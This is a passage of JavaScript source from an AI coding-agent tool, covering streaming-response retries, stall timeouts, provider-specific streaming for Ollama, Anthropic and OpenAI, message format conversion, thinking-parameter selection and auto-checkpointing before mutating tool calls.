 * the server's verdict carried in the message, not a dropped pipe — retrying a
 * connection that never dropped won't help and could double-bill).
 *
 * Safe to act on at the dispatch seam because any error that propagates OUT of
 * `_chat*Streaming` is either an abort or a drop with ZERO output already
 * streamed (partial-output drops are preserved internally and never throw) — so
 * a retry can never duplicate visible text. Pure + exported for tests.
 */
// Re-exported from the shared classifier (src/lib/stream-retry.js) so agent-core
// internals and existing test imports keep resolving it from this module, while
// the agent and chat streaming paths share ONE definition (no drift). The retry
// budget constants (STREAM_RETRY_MAX / STREAM_RETRY_BASE_MS) come from there too.
export const _isRetryableStreamError = isRetryableStreamError;
// 2.1.185 parity: when a streaming response goes silent mid-flight (the TCP
// connection is alive but no bytes arrive — a slow/overloaded API), surface a
// "waiting for API response" hint after this many ms instead of leaving the
// user staring at a frozen spinner. Upstream raised this from 10s to 20s.
const STREAM_STALL_MS = 20000;
// Hard inactivity timeout: a stream silent for this long is treated as a dead
// connection — the watchdog cancels the reader and throws a RETRYABLE error so
// `_retryStreamingChat` re-issues the request instead of hanging forever.
// Default 180s mirrors the long-standing `cc chat`/`cc ask` stall guard
// (chat-core.js STREAM_STALL_MS / CC_CHAT_STALL_MS) — generous enough that even
// a slow local model's first token arrives in time, while still recovering from
// a genuinely dead connection by default. Set llm.streamStallTimeoutMs (or pass
// streamStallTimeoutMs: 0) to tune or disable. The 20s hint above still fires
// first. Must exceed STREAM_STALL_MS.
const STREAM_STALL_TIMEOUT_MS = 180000;
const _STREAM_STALL = Symbol("stream-stall");

/** Bound the whole JSON attempt, including headers and a stalled body read. */
async function _withModelResponseDeadline(
  operation,
  signal,
  configuredTimeout,
  timeoutMessage = "OpenAI Responses request timed out before its complete response was received",
) {
  const timeoutMs = configuredTimeout ?? STREAM_STALL_TIMEOUT_MS;
  if (timeoutMs === 0) return operation(signal);
  if (!Number.isFinite(timeoutMs) || timeoutMs < 0 || timeoutMs > 2_147_483_647)
    throw new RangeError("Invalid model response timeout");
  const controller = new AbortController();
  const requestSignal = signal
    ? AbortSignal.any([signal, controller.signal])
    : controller.signal;
  const timer = setTimeout(() => {
    controller.abort(createModelResponseTimeout(timeoutMessage));
  }, timeoutMs);
  timer.unref?.();
  try {
    throwIfAborted(requestSignal);
    return await raceWithAbort(operation(requestSignal), requestSignal);
  } finally {
    clearTimeout(timer);
  }
}

const LK_MODEL_RETRY = Symbol("LK model retry");
const deferredLkModelRetries = new WeakSet();

/**
 * Retry a model attempt after transient connection failures. Standard stream
 * retries use bounded exponential backoff. LK outage recovery uses a fixed,
 * cancellable interval and also recognizes explicit service unavailability.
 *
 * @param {() => Promise<any>} streamFn  invokes one `_chat*Streaming` attempt
 * @param {object} opts  { signal?, retries?, baseDelayMs?, onRetry?, strictRetryObserver?, sleep? }
 */
export async function _retryStreamingChat(streamFn, opts = {}) {
  // Default budget honors CC_MAX_RETRIES / CLAUDE_CODE_MAX_RETRIES (capped 15);
  // an explicit opts.retries still wins (tests / callers that pin it).
  const retries =
    opts.retries ??
    (opts.lkOutageIntervalMs
      ? resolveLkOutageRetryLimit()
      : resolveStreamRetryMax());
  const base = opts.baseDelayMs ?? STREAM_RETRY_BASE_MS;
  const signal = opts.signal;
  const now = typeof opts.now === "function" ? opts.now : Date.now;
  let attempt = 0;
  let unsettledResponseRetried = false;
  for (;;) {
    throwIfAborted(signal);
    const attemptStartedAt = now();
    try {
      return await streamFn(attempt);
    } catch (err) {
      if (attempt >= retries) throw err;
      const attemptEndedAt = now();
      let delayMs;
      if (opts.lkOutageIntervalMs) {
        delayMs = resolveLkOutageRetryDelay(
          err,
          opts.lkOutageIntervalMs,
          signal,
          attemptEndedAt,
          unsettledResponseRetried,
        );
      } else if (
        (!opts.requirePreDispatch || providerRequestWasNotSent(err)) &&
        _isRetryableStreamError(err, signal)
      ) {
        delayMs = resolveStreamRetryDelay(err, attempt + 1, {
          baseDelayMs: base,
          now: attemptEndedAt,
        });
      }
      if (delayMs == null) throw err;
      if (
        opts.lkOutageIntervalMs &&
        opts.deferLkModelRetry &&
        attempt === 0 &&
        (isEarlyLkUpstreamError(err) || isProviderModelUnavailable(err))
      ) {
        // Transfer the existing replay allowance to a new model call. The
        // agent loop will open a separate usage boundary for that model.
        const serverDelay = resolveStreamRetryDelay(err, 1, {
          baseDelayMs: 0,
          maxDelayMs: 2_147_483_647,
          now: attemptEndedAt,
        });
        if (serverDelay > 0)
          await waitForStreamRetry(serverDelay, signal, { sleep: opts.sleep });
        deferredLkModelRetries.add(err);
        throw err;
      }
      unsettledResponseRetried ||= isLkUnsettledResponseFailure(err);
      attempt++;
      if (
        opts.strictRetryObserver === true &&
        typeof opts.onRetry !== "function"
      ) {
        throw _runtimeUsageBoundaryFailure(
          null,
          "CC_RETRY_OBSERVER_REQUIRED",
          "Strict streaming retry requires a synchronous persistence observer",
        );
      }
      if (typeof opts.onRetry === "function") {
        try {
          const observation = opts.onRetry(attempt, err, {
            durationMs: Math.max(0, attemptEndedAt - attemptStartedAt),
            ...(opts.lkOutageIntervalMs ? { retryDelayMs: delayMs } : {}),
            ...(opts.lkBackup && attempt % 2 === 1 ? { lkBackup: true } : {}),
          });
          if (observation && typeof observation.then === "function") {
            void Promise.resolve(observation).catch(() => {});
            if (opts.strictRetryObserver === true) {
              const observerError = new Error(
                "Strict retry observer must be synchronous",
              );
              observerError.code = "CC_RETRY_OBSERVER_ASYNC";
              throw observerError;
            }
          }
        } catch (observerError) {
          // A persisted usage ledger must record the failed attempt before a
          // second billable transport attempt starts. Strict hosts opt into a
          // fail-closed observer; legacy/unpersisted callers retain the former
          // best-effort notification behavior.
          if (
            opts.strictRetryObserver === true ||
            observerError?.code === "CC_SESSION_PERSISTENCE_FAILED"
          ) {
            throw _runtimeUsageBoundaryFailure(
              observerError,
              observerError?.code || "CC_RETRY_PERSISTENCE_FAILED",
              "Streaming retry persistence failed",
            );
          }
        }
      }
      await waitForStreamRetry(delayMs, signal, { sleep: opts.sleep });
    }
  }
}

/**
 * Finalize a partial stream into the standard {message, usage} shape after a
 * mid-stream connection drop: marks the message truncated and drops any
 * half-streamed tool_call (its JSON args are incomplete and not safely
 * executable), so the agent loop treats it as a partial text answer and ends
 * the turn showing what the user already saw.
 */
function _finalizeTruncatedStream(finalize, state) {
  const out = finalize(state);
  if (out.message && out.message.tool_calls) delete out.message.tool_calls;
  if (out.message) out.message._truncated = true;
  return out;
}

// Wrap a ReadableStream reader so the read loop yields chunk values while a
// watchdog (a) fires `onStall(elapsedMs, stallTimeoutMs)` at most once per silent
// gap longer than `stallMs` (2.1.185 stream-stall hint; the 2nd arg lets the hint
// surface the auto-retry deadline, 0 when no timeout) and (b) — when `stallTimeoutMs` is
// set — cancels the reader and throws a RETRYABLE ETIMEDOUT after that long a
// silence, so a permanently dead-but-open connection recovers via the retry
// layer instead of hanging forever. The SAME in-flight read() promise is
// re-raced against a fresh timer each tick, so no chunk is ever dropped or
// double-read; `done`, errors, and aborts propagate unchanged. With neither a
// hook nor a timeout this degrades to a plain read loop (zero extra timers).
export async function* _iterateStreamWithStall(reader, opts = {}) {
  const onStall = typeof opts.onStall === "function" ? opts.onStall : null;
  const stallMs = opts.stallMs ?? STREAM_STALL_MS;
  const timeoutMs =
    opts.stallTimeoutMs == null ? STREAM_STALL_TIMEOUT_MS : opts.stallTimeoutMs;
  for (;;) {
    const readP = reader.read();
    // Fast path: nothing to watch for — await the chunk directly.
    if (!onStall && !timeoutMs) {
      const { done, value } = await readP;
      if (done) return;
      yield value;
      continue;
    }
    const start = Date.now();
    let notified = false;
    let result;
    for (;;) {
      const elapsed = Date.now() - start;
      // Hard inactivity timeout reached: cancel the dead stream (release the
      // socket) and throw a retryable error the dispatch seam re-issues.
      if (timeoutMs && elapsed >= timeoutMs) {
        try {
          // Cancellation itself can hang on a broken transport. Observe its
          // rejection, but never let it postpone the authoritative timeout.
          void Promise.resolve(reader.cancel()).catch(() => {});
        } catch {
          /* best-effort release — the throw below is what matters */
        }
        throw createModelResponseTimeout(
          `stream stalled: no data from API for ${Math.round(elapsed / 1000)}s`,
        );
      }
      // Wake at whichever fires first: the one-shot stall hint or the timeout.
      const waits = [];
      if (onStall && !notified) waits.push(stallMs - elapsed);
      if (timeoutMs) waits.push(timeoutMs - elapsed);
      const nextWait = waits.length ? Math.max(0, Math.min(...waits)) : null;
      if (nextWait == null) {
        // Hint already fired and no timeout — just wait for the chunk.
        result = await readP;
        break;
      }
      let timer;
      const wakeP = new Promise((resolve) => {
        timer = setTimeout(() => resolve(_STREAM_STALL), nextWait);
        if (timer && typeof timer.unref === "function") timer.unref();
      });
      let r;
      try {
        r = await Promise.race([readP, wakeP]);
      } finally {
        clearTimeout(timer);
      }
      if (r === _STREAM_STALL) {
        // A timer woke us. Fire the one-shot hint if we've crossed stallMs; the
        // loop re-evaluates `elapsed` to decide hint-vs-hard-timeout next tick.
        if (onStall && !notified && Date.now() - start >= stallMs) {
          notified = true;
          try {
            // 2.1.185: pass the hard-timeout deadline so the hint can tell the
            // user when the dead-but-open stream will be auto-retried (0 = no
            // timeout configured → caller shows no retry deadline).
            onStall(Date.now() - start, timeoutMs || 0);
          } catch {
            /* stall hint is best-effort — never break the stream over it */
          }
        }
        continue; // keep awaiting the SAME read() against a fresh timer
      }
      result = r;
      break;
    }
    if (result.done) return;
    yield result.value;
  }
}

async function _chatOllamaStreaming(
  apiUrl,
  body,
  onToken,
  signal,
  onStall,
  stallMs,
  stallTimeoutMs,
) {
  const response = await ollamaProviderFetch(apiUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    signal,
    body: JSON.stringify({ ...body, stream: true }),
  });
  if (!response.ok) {
    throw await createProviderResponseError("ollama", response);
  }
  const retryMetadata = captureStreamRetryMetadata(response);
  const state = _ollamaInitState();
  const ui = _streamUiCallbacks(onToken);
  const reader = response.body.getReader();
  const decoder = new TextDecoder();
  let buf = "";
  try {
    for await (const value of _iterateStreamWithStall(reader, {
      onStall,
      stallMs,
      stallTimeoutMs,
    })) {
      buf += decoder.decode(value, { stream: true });
      let idx;
      while ((idx = buf.indexOf("\n")) >= 0) {
        _ollamaReduceLine(state, buf.slice(0, idx), ui.onToken);
        await ui.settle();
        buf = buf.slice(idx + 1);
      }
    }
    if (buf.trim()) {
      _ollamaReduceLine(state, buf, ui.onToken);
      await ui.settle();
    }
  } catch (err) {
    attachStreamRetryMetadata(err, retryMetadata);
    if (!ui.hasVisibleOutput() && !state.content && state.toolCalls?.length)
      err.noReplay = true;
    if (
      _streamErrorDisposition(
        err,
        signal,
        state.content,
        ui.hasVisibleOutput(),
      ) === "rethrow"
    )
      throw err;
    return _finalizeTruncatedStream(_ollamaFinalize, state);
  }
  return _ollamaFinalize(state);
}

async function _chatAnthropicStreaming(
  apiUrl,
  body,
  extraHeaders,
  onToken,
  signal,
  onThinking,
  onStall,
  stallMs,
  stallTimeoutMs,
  fetchModel = providerFetch,
) {
  const response = await fetchModel(apiUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json", ...extraHeaders },
    signal,
    body: JSON.stringify(body),
  });
  if (!response.ok) {
    throw await createProviderResponseError("anthropic", response);
  }
  const retryMetadata = captureStreamRetryMetadata(response);
  const state = _anthropicInitState();
  const ui = _streamUiCallbacks(onToken, onThinking);
  const reader = response.body.getReader();
  const decoder = new TextDecoder();
  let buf = "";
  try {
    for await (const value of _iterateStreamWithStall(reader, {
      onStall,
      stallMs,
      stallTimeoutMs,
    })) {
      buf += decoder.decode(value, { stream: true });
      const lines = buf.split("\n");
      buf = lines.pop() || "";
      for (const line of lines) {
        _anthropicReduceLine(state, line, ui.onToken, ui.onThinking);
        await ui.settle();
      }
    }
    if (buf.trim()) {
      _anthropicReduceLine(state, buf, ui.onToken, ui.onThinking);
      await ui.settle();
    }
  } catch (err) {
    attachStreamRetryMetadata(err, retryMetadata);
    if (
      !ui.hasVisibleOutput() &&
      !state.text &&
      Object.values(state.blocks).some((block) => block.type === "tool_use")
    )
      err.noReplay = true;
    if (
      _streamErrorDisposition(
        err,
        signal,
        state.text,
        ui.hasVisibleOutput(),
      ) === "rethrow"
    )
      throw err;
    return _finalizeTruncatedStream(_anthropicFinalize, state);
  }
  return _anthropicFinalize(state);
}

async function _chatOpenAIStreaming(
  apiUrl,
  body,
  apiKey,
  onToken,
  signal,
  provider,
  onStall,
  stallMs,
  stallTimeoutMs,
  providerRequestId = null,
  fetchModel = providerFetch,
  retryLkResponseTimeout = false,
) {
  const response = await fetchModel(apiUrl, {
    method: "POST",
    ...(provider === "custom" ? { redirect: "error" } : {}),
    headers: {
      "Content-Type": "application/json",
      ...(apiKey ? { Authorization: `Bearer ${apiKey}` } : {}),
      ...(providerRequestId
        ? { "X-Client-Request-Id": providerRequestId }
        : {}),
    },
    signal,
    body: JSON.stringify(body),
  }).catch((error) => {
    throw provider === "custom" ? markProviderConnectFailure(error) : error;
  });
  if (!response.ok) {
    throw await createProviderResponseError(provider, response);
  }
  const retryMetadata = captureStreamRetryMetadata(response);
  const state = _openaiInitState();
  const ui = _streamUiCallbacks(onToken);
  const reader = response.body.getReader();
  const decoder = new TextDecoder();
  let buf = "";
  try {
    for await (const value of _iterateStreamWithStall(reader, {
      onStall:
        provider === "custom" && typeof onStall === "function"
          ? (elapsedMs) => onStall(elapsedMs, 0)
          : onStall,
      stallMs,
      stallTimeoutMs,
    })) {
      buf += decoder.decode(value, { stream: true });
      const lines = buf.split("\n");
      buf = lines.pop() || "";
      for (const line of lines) {
        _openaiReduceLine(state, line, ui.onToken);
        await ui.settle();
      }
    }
    if (buf.trim()) {
      _openaiReduceLine(state, buf, ui.onToken);
      await ui.settle();
    }
  } catch (err) {
    attachStreamRetryMetadata(err, retryMetadata);
    if (err?.code === CHAT_COMPLETIONS_STREAM_FAILED) {
      cancelProviderStreamReader(reader);
      throw err;
    }
    if (
      retryLkResponseTimeout &&
      isModelResponseTimeout(err) &&
      !signal?.aborted &&
      !ui.hasVisibleOutput() &&
      !state.text &&
      !state.finishReason &&
      !state.streamDone &&
      state.tools.length === 0 &&
      state.inputTokens == null &&
      state.outputTokens == null
    ) {
      cancelProviderStreamReader(reader);
      throw err;
    }
    if (
      provider === "custom" &&
      !signal?.aborted &&
      !isFormalBudgetError(err) &&
      err?.isOutputBackpressureFailure !== true
    ) {
      return {
        ..._finalizeTruncatedStream(_openaiFinalize, state),
        streamFailure: markUnknownProviderOutcome(err),
      };
    }
    if (!ui.hasVisibleOutput() && !state.text && state.tools.length)
      err.noReplay = true;
    if (
      _streamErrorDisposition(
        err,
        signal,
        state.text,
        ui.hasVisibleOutput(),
      ) === "rethrow"
    )
      throw err;
    const out = _finalizeTruncatedStream(_openaiFinalize, state);
    const providerReceipt = _openAIProviderRequestReceipt(
      response,
      { id: state.responseId },
      providerRequestId,
    );
    if (providerReceipt) out.providerReceipt = providerReceipt;
    return out;
  }
  const out = _openaiFinalize(state);
  if (provider === "custom" && !state.streamDone)
    out.streamFailure = markUnknownProviderOutcome(
      new Error("Model stream ended before its completion marker"),
    );
  const providerReceipt = _openAIProviderRequestReceipt(
    response,
    { id: state.responseId },
    providerRequestId,
  );
  if (providerReceipt) out.providerReceipt = providerReceipt;
  return out;
}

async function _chatOpenAIResponsesStreaming(
  apiUrl,
  body,
  apiKey,
  onToken,
  signal,
  onThinking,
  onStall,
  stallMs,
  stallTimeoutMs,
  providerRequestId = null,
  fetchModel = providerFetch,
) {
  const response = await fetchModel(apiUrl, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Authorization: `Bearer ${apiKey}`,
      ...(providerRequestId
        ? { "X-Client-Request-Id": providerRequestId }
        : {}),
    },
    signal,
    body: JSON.stringify(body),
  });
  if (!response.ok) {
    throw await createProviderResponseError("openai", response);
  }
  const retryMetadata = captureStreamRetryMetadata(response);
  const state = createOpenAIResponsesStreamState();
  const ui = _streamUiCallbacks(onToken, onThinking);
  const reader = response.body.getReader();
  const decoder = new TextDecoder();
  let buf = "";
  try {
    responses: for await (const value of _iterateStreamWithStall(reader, {
      onStall,
      stallMs,
      stallTimeoutMs,
    })) {
      buf += decoder.decode(value, { stream: true });
      const lines = buf.split("\n");
      buf = lines.pop() || "";
      for (const line of lines) {
        reduceOpenAIResponsesStreamLine(state, line, ui.onToken, ui.onThinking);
        await ui.settle();
        if (state.terminalError) throw state.terminalError;
        if (state.normalized) {
          // response.completed/incomplete is authoritative. Some gateways
          // leave the HTTP stream alive after it; socket EOF is not required.
          // Observe an already-queued transport error (especially cancellation)
          // without waiting for a pending trailing read to finish.
          await Promise.race([reader.read(), Promise.resolve()]);
          throwIfAborted(signal);
          try {
            void Promise.resolve(reader.cancel()).catch(() => {});
          } catch {
            // The terminal response is already complete; cleanup is best effort.
          }
          buf = "";
          break responses;
        }
      }
    }
    if (buf.trim()) {
      reduceOpenAIResponsesStreamLine(state, buf, ui.onToken, ui.onThinking);
      await ui.settle();
    }
  } catch (error) {
    if (state.terminalError) throw state.terminalError;
    attachStreamRetryMetadata(error, retryMetadata);
    if (
      !ui.hasVisibleOutput() &&
      !state.text &&
      state.outputItems.some((item) => item?.type === "function_call")
    )
      error.noReplay = true;
    if (
      !state.normalized &&
      _streamErrorDisposition(
        error,
        signal,
        state.text,
        ui.hasVisibleOutput(),
      ) === "rethrow"
    ) {
      throw error;
    }
    throwIfAborted(signal);
    if (isAbortError(error) || error?.isOutputBackpressureFailure === true)
      throw error;
    const out = state.normalized
      ? finalizeOpenAIResponsesStream(state)
      : _finalizeTruncatedStream(finalizeOpenAIResponsesStream, state);
    const responseId = out.responseId || state.responseId;
    delete out.responseId;
    const providerReceipt = _openAIProviderRequestReceipt(
      response,
      { id: responseId },
      providerRequestId,
    );
    if (providerReceipt) out.providerReceipt = providerReceipt;
    return out;
  } finally {
    try {
      reader.releaseLock?.();
    } catch {
      // A cancelled or still-settling reader can reject lock release.
    }
  }
  const out = finalizeOpenAIResponsesStream(state);
  if (out.usage)
    out.usage = preserveRequestedServiceTierEvidence(
      out.usage,
      body.service_tier,
    );
  const responseId = out.responseId || state.responseId;
  delete out.responseId;
  const providerReceipt = _openAIProviderRequestReceipt(
    response,
    { id: responseId },
    providerRequestId,
  );
  if (providerReceipt) out.providerReceipt = providerReceipt;
  return out;
}

/**
 * Convert cc's internal OpenAI-shaped messages into Anthropic content-block
 * messages. Internal shape: {role:"user"|"assistant"|"tool", content,
 * tool_calls?, _thinkingBlocks?}. Anthropic shape: {role:"user"|"assistant",
 * content: string | block[]} — assistant tool calls become {type:"tool_use"}
 * blocks; tool results become {type:"tool_result"} blocks inside a USER turn,
 * with consecutive results merged. Preserved thinking blocks (with signature)
 * are replayed FIRST in the assistant turn (the API requires them ahead of
 * tool_use when continuing a thinking+tool turn). Exported for tests.
 */
export function _toAnthropicMessages(msgs, onMapping = null) {
  const out = [];
  let pendingResults = [];
  let pendingIndexes = [];
  const point = (path) => ({ path, start: null, end: null });
  const flush = () => {
    if (pendingResults.length) {
      pendingIndexes.forEach((index, position) =>
        onMapping?.(index, [
          point("/messages/" + out.length + "/content/" + position),
        ]),
      );
      out.push({ role: "user", content: pendingResults });
      pendingResults = [];
      pendingIndexes = [];
    }
  };
  for (const [sourceIndex, m] of (msgs || []).entries()) {
    if (!m) continue;
    if (m.role === "tool") {
      pendingIndexes.push(sourceIndex);
      pendingResults.push({
        type: "tool_result",
        tool_use_id: m.tool_call_id,
        content:
          typeof m.content === "string"
            ? m.content
            : JSON.stringify(m.content ?? ""),
      });
      continue;
    }
    flush();
    onMapping?.(sourceIndex, [point("/messages/" + out.length)]);
    if (m.role === "assistant") {
      const blocks = [];
      if (Array.isArray(m._thinkingBlocks)) {
        for (const tb of m._thinkingBlocks) blocks.push(tb);
      }
      if (typeof m.content === "string" && m.content.trim()) {
        blocks.push({ type: "text", text: m.content });
      } else if (Array.isArray(m.content)) {
        for (const b of m.content) blocks.push(b);
      }
      if (Array.isArray(m.tool_calls)) {
        for (const tc of m.tool_calls) {
          const raw = tc.function?.arguments;
          let input = {};
          try {
            input =
              typeof raw === "string" ? JSON.parse(raw || "{}") : raw || {};
          } catch {
            input = {};
          }
          blocks.push({
            type: "tool_use",
            id: tc.id,
            name: tc.function?.name,
            input,
          });
        }
      }
      out.push({
        role: "assistant",
        content: blocks.length ? blocks : m.content || "",
      });
    } else {
      // user turn: pass content through (string or already-block array). When
      // it carries OpenAI-style `image_url` parts (`cc agent --image`), convert
      // them to Anthropic `image` blocks; text parts and any other blocks pass
      // through unchanged.
      let content = m.content;
      if (Array.isArray(content)) {
        content = content.map((b) =>
          b?.type === "image_url" ? imageUrlBlockToAnthropic(b) || b : b,
        );
      }
      out.push({ role: "user", content });
    }
  }
  flush();
  return out;
}

/** Map a Claude-Code-style intensity to an Anthropic effort level. */
function _intensityToEffort(want) {
  switch (String(want)) {
    case "ultra":
    case "ultrathink":
      return "xhigh";
    case "hard":
    case "think-hard":
    case "harder":
      return "high";
    case "think":
      return "medium";
    default:
      return "high"; // bare `true` → a sensible default for intelligence work
  }
}

/** Build an opt-in Responses reasoning request without changing default cost. */
export function _openAIResponsesReasoningParams(
  options = {},
  modelProfile = null,
) {
  return createOpenAIResponsesReasoning(options, modelProfile);
}

/**
 * Decide the Anthropic `thinking` request params for a model. Returns null
 * (off) on legacy models unless the caller opts in via options.thinking
 * (true | "think" | "hard" | "ultra"). Model-aware per the Claude API:
 *   - exact Haiku 5.5 → adaptive/medium by default, explicitly disableable
 *   - Opus 4.6/4.7/4.8, Sonnet 4.6 → adaptive thinking + output_config.effort
 *   - Sonnet 4.5 / Opus 4.0-4.5 / older → legacy enabled+budget (< max_tokens)
 *   - other models, including older Haiku → null (no explicit thinking)
 * temperature is never added (it 400s on Opus 4.7/4.8). Note: `xhigh`/`max`
 * effort are Opus-tier — on Sonnet they may error; left to the caller's intent.
 * RUNTIME-UNVERIFIED — no Anthropic key to validate the wire shape live.
 * Exported for tests.
 */
export function _anthropicThinkingParams(
  model,
  options = {},
  maxTokens = 8192,
) {
  const m = String(model || "").toLowerCase();
  if (m === "claude-haiku-5-5") return haiku55ThinkingParams(m, options);
  const want = options?.thinking;
  if (!want) return null; // off by default → request unchanged
  const adaptive = /opus-4-(6|7|8)/.test(m) || /sonnet-4-6/.test(m);
  const legacy =
    /sonnet-4-5/.test(m) ||
    /opus-4-(0|1|5)/.test(m) ||
    /sonnet-4-0/.test(m) ||
    /sonnet-3/.test(m) ||
    /opus-3/.test(m);
  if (adaptive) {
    const params = { thinking: { type: "adaptive" } };
    const effort =
      typeof options.thinkingEffort === "string"
        ? options.thinkingEffort
        : _intensityToEffort(want);
    if (effort) params.output_config = { effort };
    return params;
  }
  if (legacy) {
    // Neither transport enables the interleaved-thinking beta exception.
    // Preserve both explicit intents: do not raise the cap or disable thinking.
    if (maxTokens <= 1024) {
      throw Object.assign(
        new RangeError(
          "Anthropic manual thinking requires maxOutputTokens greater than 1024; choose a larger output cap or explicitly disable thinking.",
        ),
        { code: "CC_ANTHROPIC_THINKING_OUTPUT_CAP_INVALID" },
      );
    }
    let budget = Number(options.thinkingBudget) || 8000;
    // budget_tokens must be strictly < max_tokens (min 1024) on legacy models
    if (budget >= maxTokens) budget = Math.max(1024, Math.floor(maxTokens / 2));
    return { thinking: { type: "enabled", budget_tokens: budget } };
  }
  return null; // unknown / Haiku → no thinking
}

export function _normalizeAnthropicResponse(data) {
  const content = data.content || [];
  const textBlocks = content.filter((b) => b.type === "text");
  const toolBlocks = content.filter((b) => b.type === "tool_use");
  const thinkingBlocks = content.filter(
    (b) => b.type === "thinking" || b.type === "redacted_thinking",
  );

  const message = {
    role: "assistant",
    content: textBlocks.map((b) => b.text).join("\n") || "",
  };

  if (toolBlocks.length > 0) {
    message.tool_calls = toolBlocks.map((b) => ({
      id: b.id,
      type: "function",
      function: {
        name: b.name,
        arguments: JSON.stringify(b.input),
      },
    }));
  }

  // Preserve thinking blocks VERBATIM (incl. signature) so the agent loop can
  // replay them on the next tool turn — required when extended thinking is on,
  // harmless (absent) otherwise. _toAnthropicMessages re-emits them first.
  if (thinkingBlocks.length > 0) {
    message._thinkingBlocks = thinkingBlocks;
  }

  return { message };
}

// ─── Agent loop (async generator) ─────────────────────────────────────────

// Tools that never mutate the workspace — auto-checkpoint skips these.
const _CHECKPOINT_READ_ONLY = new Set([
  "read_file",
  "search_files",
  "code_intelligence",
  "list_dir",
  "list_skills",
  "search_sessions",
]);

function isCheckpointReadOnly(toolContext, toolName, toolArgs) {
  if (_CHECKPOINT_READ_ONLY.has(toolName)) return true;
  if (
    toolName !== "git" ||
    toolContext.externalToolExecutors?.git ||
    !isReadOnlyGitCommand(toolArgs?.command)
  )
    return false;
  const command = normalizeGitCommand(toolArgs.command);
  if (gitToolInputError(command)) return false;
  // Read commands can explicitly write output or invoke external drivers.
  // Keep their recovery snapshot, including abbreviated long options.
  const args = tokenizeShellWords(command).slice(1);
  const separator = args.indexOf("--");
  return !(separator < 0 ? args : args.slice(0, separator)).some((arg) => {
    const option = arg.split("=", 1)[0];
    return (
      option.startsWith("--") &&
      ["--output", "--ext-diff", "--textconv"].some((flag) =>
        flag.startsWith(option),
      )
    );
  });
}

// Rolling cap on auto-checkpoints per agent session — the engine prunes the
// oldest beyond this so a long run can't accumulate unbounded refs.
const MAX_AUTO_CHECKPOINTS_PER_SESSION = 100;

let _checkpointStoreP = null;
function _loadCheckpointStore() {
  if (!_checkpointStoreP) {
    _checkpointStoreP = import("../lib/checkpoint-store.js");
  }
  return _checkpointStoreP;
}

/**
 * Best-effort auto-checkpoint of the working tree BEFORE a mutating tool runs,
 * so a later `cc checkpoint restore` can roll back to just before that tool.
 * Enabled via toolContext.autoCheckpoint; uses the git engine only (no-op
 * outside a git work tree). Never throws — checkpointing must not block a tool.
 *
 * @returns {Promise<string|null>} the checkpoint id, or null when skipped
 */
async function _autoCheckpointBeforeTool(toolContext, toolName, toolArgs) {
  if (!toolContext?.autoCheckpoint) return null;
  if (isCheckpointReadOnly(toolContext, toolName, toolArgs)) return null;
  const cwd = toolContext.cwd || process.cwd();
  try {
    const store = await _loadCheckpointStore();
    if (!store.isCheckpointAvailable(cwd)) return null;
    const res = store.createCheckpoint(cwd, {
      session: toolContext.checkpointSession || "agent",
      label: `before ${toolName}: ${formatToolArgs(toolName, toolArgs)}`.slice(
        0,
        120,
      ),
      skipIfUnchanged: true,
      // Bound auto-checkpoint history: a rolling safety net of the last N
      // mutating-tool states. Prevents unbounded ref growth + O(n²) nextId over
      // a long agentic run (rewinding 100+ tool calls back is already extreme).
      maxPerSession: MAX_AUTO_CHECKPOINTS_PER_SESSION,
    });
    return res?.id || null;
  } catch {
    return null; // checkpoint failure must never block the tool
  }
}

function _managedCheckpointUncoveredWriterReason(toolContext) {
  if (
    Array.isArray(toolContext?.additionalDirectories) &&
    toolContext.additionalDirectories.length > 0
  ) {
    return "additional_workspace_roots_not_transactional";
  }
  if (
    toolContext?.mcpClient?.servers instanceof Map &&
    toolContext.mcpClient.servers.size > 0
  ) {
    return "ambient_mcp_server_writer_not_quiescent";
  }
  const workspaceRoot = path.resolve(toolContext?.cwd || process.cwd());
  const hasOverlappingCodeIntel = [..._codeIntelPool.keys()].some(
    (candidate) => {
      const lspRoot = path.resolve(candidate);
      const workspaceToLsp = path.relative(workspaceRoot, lspRoot);
      const lspToWorkspace = path.relative(lspRoot, workspaceRoot);
      const isInside = (relative) =>
        relative === "" ||
        (relative !== ".." &&
          !relative.startsWith(`..${path.sep}`) &&
          !path.isAbsolute(relative));
      return isInside(workspaceToLsp) || isInside(lspToWorkspace);
    },
  );
  if (hasOverlappingCodeIntel) {
    return "ambient_lsp_writer_not_quiescent";
  }
  if (
    [..._backgroundShellTasks.values()].some(
      (task) => task?.status === "running",
    )
  ) {
    return "ambient_background_shell_writer_not_quiescent";
  }
  if (
    toolContext?.backgroundSubAgents instanceof Map &&
    toolContext.backgroundSubAgents.size > 0
  ) {
    return "ambient_background_agent_writer_not_quiescent";
  }
  if (toolContext?.hookSupervisor && toolContext?.settingsHooks) {
    return "asynchronous_hook_writer_not_quiescent";
  }
  return null;
}

/**
 * Async generator that drives the agentic tool-use loop.
 *
 * Yields events:
 *   { type: "slot-filling", slot, question }  — when asking user for missing info
 *   { type: "checkpoint", id, tool }          — auto-checkpoint before a mutating tool
 *   { type: "tool-executing", tool, args }
 *   { type: "tool-result", tool, result, error }
 *   { type: "model-usage-started", callId, provider, model, source }
 *   { type: "provider-request-receipt", source, workflowEffectId, clientRequestId, requestId, responseId }
 *   { type: "token-usage", callId, provider, model, usage, source? }
 *   { type: "model-usage-unknown", callId, provider, model, source, code }
 *   { type: "response-complete", content }
 *
 * @param {Array} messages - mutable messages array (will be appended to)
 * @param {object} options - provider, model, baseUrl, apiKey, contextEngine, hookDb, skillLoader, cwd, slotFiller, interaction
 */
const _autoCompactionUsageStates = new WeakMap();
const _autoCompactorInstrumentation = new WeakMap();

function _newModelUsageCallId(source = "model") {
  // UUIDs are generated locally and contain no session/run/user material. The
  // fixed prefixes keep the identifier useful in diagnostics while remaining
  // far below the persisted ledger's 128-character ceiling.
  const prefix =
    source === "semantic-compaction"
      ? "cmp"
      : source === "subagent"
        ? "sub"
        : "mdl";
  return `${prefix}-${randomUUID()}`;
}

const WORKFLOW_EFFECT_ID_RE = /^sha256:[a-f0-9]{64}$/;
const WORKFLOW_CHILD_EFFECT_PROTOCOL = "cc-workflow-child-effect/v1";
const WORKFLOW_TOOL_CALL_ID_RE = /^[\x21-\x7e]{1,512}$/;

function _normalizeWorkflowEffectId(value) {
  if (value == null) return null;
  if (typeof value !== "string" || !WORKFLOW_EFFECT_ID_RE.test(value)) {
    throw new TypeError("workflowEffectId must be a canonical sha256 identity");
  }
  return value;
}

